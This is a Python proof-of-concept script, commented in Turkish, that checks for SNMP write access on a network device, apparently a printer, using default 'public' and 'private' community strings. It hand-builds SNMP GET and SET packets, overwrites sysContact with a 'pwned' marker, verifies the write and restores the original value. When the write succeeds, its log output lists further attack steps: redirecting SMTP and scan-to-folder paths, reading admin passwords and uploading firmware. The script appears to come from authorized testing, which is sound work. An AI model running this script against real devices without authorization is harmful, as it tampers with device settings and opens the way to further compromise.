"""
SNMP WRITE takeover proof — Tests SNMP write access on target device
Target:  configurable, community=private
Value:  sysContact OID (1.3.6.1.2.1.1.4.0)

Steps:
  1. Read and save original sysContact
  2. Write temporary value via SNMP SET
  3. Read back and verify (proof of write access)
  4. Restore original value
  5. Verify restoration
"""
import socket, time, pathlib, binascii

# ── Configure these for your network ──
TARGET  = "192.168.1.1"  # Target device with SNMP enabled
PORT    = 161
RW_COMMUNITY = "private"
RO_COMMUNITY = "public"
LOG = pathlib.Path(__file__).with_name("snmp_takeover_proof.log")

sysContact_OID = [1,3,6,1,2,1,1,4,0]
sysName_OID    = [1,3,6,1,2,1,1,5,0]

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")

LOG.write_text(f"=== SNMP TAKEOVER PROOF {time.strftime('%Y-%m-%d %H:%M:%S')} ===\n", encoding="utf-8")

# ---- ASN.1 BER yardimcilar ----
def enc_len(n):
    if n < 128: return bytes([n])
    s = []
    while n:
        s.insert(0, n & 0xff); n >>= 8
    return bytes([0x80 | len(s)]) + bytes(s)

def enc_oid(parts):
    first = 40*parts[0] + parts[1]
    body = bytes([first])
    for p in parts[2:]:
        if p < 128:
            body += bytes([p])
        else:
            enc = []
            while p:
                enc.insert(0, (p & 0x7f) | 0x80)
                p >>= 7
            enc[-1] &= 0x7f
            body += bytes(enc)
    return bytes([0x06]) + enc_len(len(body)) + body

def enc_int(n):
    if n == 0: return bytes([0x02, 0x01, 0x00])
    body = []
    while n:
        body.insert(0, n & 0xff); n >>= 8
    return bytes([0x02]) + enc_len(len(body)) + bytes(body)

def enc_octet(s):
    if isinstance(s, str): s = s.encode('utf-8')
    return bytes([0x04]) + enc_len(len(s)) + s

def enc_null():
    return bytes([0x05, 0x00])

def enc_seq(tag, payload):
    return bytes([tag]) + enc_len(len(payload)) + payload

def make_snmp(community, pdu_tag, oid_parts, value=None, req_id=1):
    """pdu_tag: 0xa0=Get, 0xa3=Set"""
    if value is None:
        val_enc = enc_null()
    else:
        val_enc = enc_octet(value)
    varbind = enc_seq(0x30, enc_oid(oid_parts) + val_enc)
    varbinds = enc_seq(0x30, varbind)
    pdu_body = enc_int(req_id) + enc_int(0) + enc_int(0) + varbinds
    pdu = enc_seq(pdu_tag, pdu_body)
    msg = enc_int(1) + enc_octet(community) + pdu  # version=1 (v2c)
    return enc_seq(0x30, msg)

def parse_snmp_value(resp):
    """Response'tan ilk varbind'in OCTET STRING degerini cikar."""
    # cok basit: son OCTET STRING'i bul (varbind'teki)
    i = 0
    strings = []
    while i < len(resp):
        if resp[i] == 0x04:
            if resp[i+1] & 0x80:
                lenlen = resp[i+1] & 0x7f
                length = int.from_bytes(resp[i+2:i+2+lenlen], 'big')
                start = i+2+lenlen
            else:
                length = resp[i+1]; start = i+2
            try:
                val = resp[start:start+length]
                if val:
                    strings.append(val.decode('utf-8', errors='replace'))
            except Exception:
                pass
            i = start + length
        else:
            i += 1
    # ilk olan community string, sonraki varbind value
    return strings[-1] if len(strings) >= 2 else (strings[0] if strings else None)

def snmp_call(community, pdu_tag, oid, value=None, timeout=3):
    pkt = make_snmp(community, pdu_tag, oid, value, req_id=int(time.time()*1000) & 0x7fffffff)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(pkt, (TARGET, PORT))
    resp, _ = s.recvfrom(4096)
    s.close()
    return parse_snmp_value(resp)

log(f"Hedef: {TARGET}:{PORT}")
log(f"OID: {'.'.join(map(str, sysContact_OID))} (sysContact)")
log("")

# ---- Adim 1: Orijinal degeri oku ----
log("=== ADIM 1: Orijinal sysContact degerini oku ===")
try:
    original = snmp_call(RO_COMMUNITY, 0xa0, sysContact_OID)  # 0xa0 = Get
    log(f"  Orijinal deger: '{original}'")
except Exception as e:
    log(f"  HATA: Okuma basarisiz: {e}")
    log("  Test durduruldu — Konica ulasılmiyor, SNMP erisim durumu degismis olabilir.")
    raise SystemExit(1)

# sysName'i de oku (bonus info)
try:
    sysname = snmp_call(RO_COMMUNITY, 0xa0, sysName_OID)
    log(f"  Bonus — sysName: '{sysname}'")
except Exception:
    pass

# ---- Adim 2: Takeover — bizim degerimizi yaz ----
log("")
log("=== ADIM 2: SNMP SET ile cihazin ayarini DEGISTIRIYORUZ ===")
ownership_marker = f"pwned_by_nac_test_{time.strftime('%Y%m%d_%H%M%S')}"
log(f"  Yeni deger: '{ownership_marker}'")
try:
    setresp = snmp_call(RW_COMMUNITY, 0xa3, sysContact_OID, ownership_marker)  # 0xa3 = Set
    log(f"  SET response (echoed value): '{setresp}'")
except Exception as e:
    log(f"  HATA: SET basarisiz: {e}")
    log("  'private' community yazma izni vermemis olabilir.")
    raise SystemExit(1)

# ---- Adim 3: Yeni degeri okuyarak ispat et ----
log("")
log("=== ADIM 3: Degisikligi dogrulama ===")
time.sleep(1)
try:
    verify = snmp_call(RO_COMMUNITY, 0xa0, sysContact_OID)
    log(f"  Cihazda simdi gorulen sysContact: '{verify}'")
    if ownership_marker in verify:
        log("  🔴🔴🔴 TAKEOVER TAM ISPAT: cihaz ayari degistirildi 🔴🔴🔴")
        log("  Bu demek ki saldirgan cihaz uzerinde YAZMA yetkisine sahip.")
        log("  Daha ileri adimlar: SMTP sunucu degistir, scan-to-folder yolu degistir,")
        log("  admin parolasi oku, config.xml indir, firmware upload.")
    else:
        log("  Degisiklik yansimadi — belki cache veya yazma reddi.")
except Exception as e:
    log(f"  HATA: Dogrulama basarisiz: {e}")

# ---- Adim 4: GERI AL — orijinali tekrar yaz ----
log("")
log("=== ADIM 4: TEMIZLIK — orijinal degeri geri yaz ===")
try:
    restoreresp = snmp_call(RW_COMMUNITY, 0xa3, sysContact_OID, original or "")
    log(f"  Restore response: '{restoreresp}'")
except Exception as e:
    log(f"  UYARI: Restore basarisiz: {e}")
    log(f"  El ile duzeltme: cihaza admin paneliyle gir, sysContact'i '{original}' olarak yaz.")

# ---- Adim 5: Geri alindigini dogrula ----
log("")
log("=== ADIM 5: Temizlik dogrulamasi ===")
time.sleep(1)
try:
    final = snmp_call(RO_COMMUNITY, 0xa0, sysContact_OID)
    log(f"  Son durum: '{final}'")
    if original and final.strip() == original.strip():
        log("  ✅ Geri yukleme basarili — cihaz orijinal haline dondu.")
    else:
        log(f"  UYARI: Orijinal '{original}', simdiki '{final}'. El ile kontrol et.")
except Exception as e:
    log(f"  HATA: Son okuma basarisiz: {e}")

log("")
log(f"=== BITTI === Log: {LOG}")
